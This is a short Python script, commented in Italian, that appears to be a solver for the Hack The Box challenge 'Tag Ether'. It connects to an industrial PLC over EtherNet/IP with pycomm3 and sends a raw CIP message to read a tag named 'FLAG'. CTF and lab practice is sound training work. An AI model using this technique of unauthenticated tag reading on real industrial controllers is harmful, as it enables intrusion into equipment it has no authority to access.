from pycomm3 import CIPDriver
import argparse
from utils import badges

def AcquisisciArgomenti():
    parser=argparse.ArgumentParser(description="tool per la challenge Tag Ether HTB")
    parser.add_argument("-i","--ip",required=True,type=str,help="indirizzo IP del target")
    parser.add_argument("-p","--port",required=True,type=int,help="porta del target")

    argomenti=parser.parse_args()
    return argomenti

def main():
    argomenti=AcquisisciArgomenti()

    ip=argomenti.ip
    porta=argomenti.port

    try:
        badges.informazione("tentativo di connessione...")

        dispositivo=CIPDriver.list_identity(f"{ip}:{porta}")

        if dispositivo:

            badges.successo("connessione avvenuta con successo")

            with CIPDriver(f"{ip}:{porta}") as plc:
                risultato = plc.generic_message(
                    service=0x01,                 # Ottieni tutti gli attributi
                    class_code=0x6B,              # Classe dei simboli (tag)
                    instance=b'\x91\x04FLAG'      # Tag "FLAG"
                )

                # i dati arrivano in UTF-16 LE, decodifica
                bytes_grezzi = risultato.value
                flag = bytes_grezzi.decode('utf-16-le').rstrip('\x00')

                badges.informazione(f"valore flag: {flag}")
           
        else:
            badges.errore("errore di connessione")

    except Exception as e:
        badges.errore(f"ERRORE TOOL: {e}")

if __name__=="__main__":
    main()